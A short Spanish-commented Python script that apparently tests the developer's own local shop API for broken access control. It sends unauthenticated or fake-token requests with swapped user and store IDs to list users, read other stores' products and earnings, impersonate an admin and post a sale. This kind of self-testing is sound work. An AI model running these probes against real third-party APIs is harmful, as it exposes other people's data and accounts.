# Llama a la API como lo haría un atacante: sin iniciar sesión (o con un token falso)
# y suplantando usuario_id. Solo imprime códigos HTTP y conteos, no datos personales.
import json, sys, urllib.request, urllib.error

B = 'http://localhost:8080/api-login'
TOKEN = sys.argv[1] if len(sys.argv) > 1 else None   # token falso opcional

def pedir(metodo, ruta, cuerpo=None):
    req = urllib.request.Request(B + ruta, method=metodo,
                                 data=json.dumps(cuerpo).encode() if cuerpo is not None else None,
                                 headers={'Content-Type': 'application/json'})
    if TOKEN:
        req.add_header('Authorization', 'Bearer ' + TOKEN)
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, json.loads(r.read() or b'{}')
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b'{}')

def contar(d):
    x = d.get('data')
    if isinstance(x, list): return f'{len(x)} registros'
    if isinstance(x, dict): return 'datos: ' + ', '.join(list(x.keys())[:4])
    return d.get('message', '')

casos = [
    ('Lista de todos los usuarios', 'GET', '/usuarios.php', None),
    ('Tiendas de otro usuario (usuario_id=3)', 'GET', '/tiendas.php?usuario_id=3', None),
    ('Productos de una tienda ajena (tienda_id=1)', 'GET', '/productos.php?tienda_id=1', None),
    ('Ganancias de una tienda ajena (tienda_id=1)', 'GET', '/dashboard.php?tienda_id=1', None),
    ('Miembros suplantando al admin (usuario_id=7)', 'GET', '/miembros.php?tienda_id=3&usuario_id=7', None),
    ('Registrar una venta en una tienda ajena', 'POST', '/venta.php', {'tienda_id': 1, 'items': [{'producto_id': 999999, 'cantidad': 1}]}),
]
for nombre, metodo, ruta, cuerpo in casos:
    codigo, d = pedir(metodo, ruta, cuerpo)
    print(f'{codigo}  {nombre}: {contar(d)}')
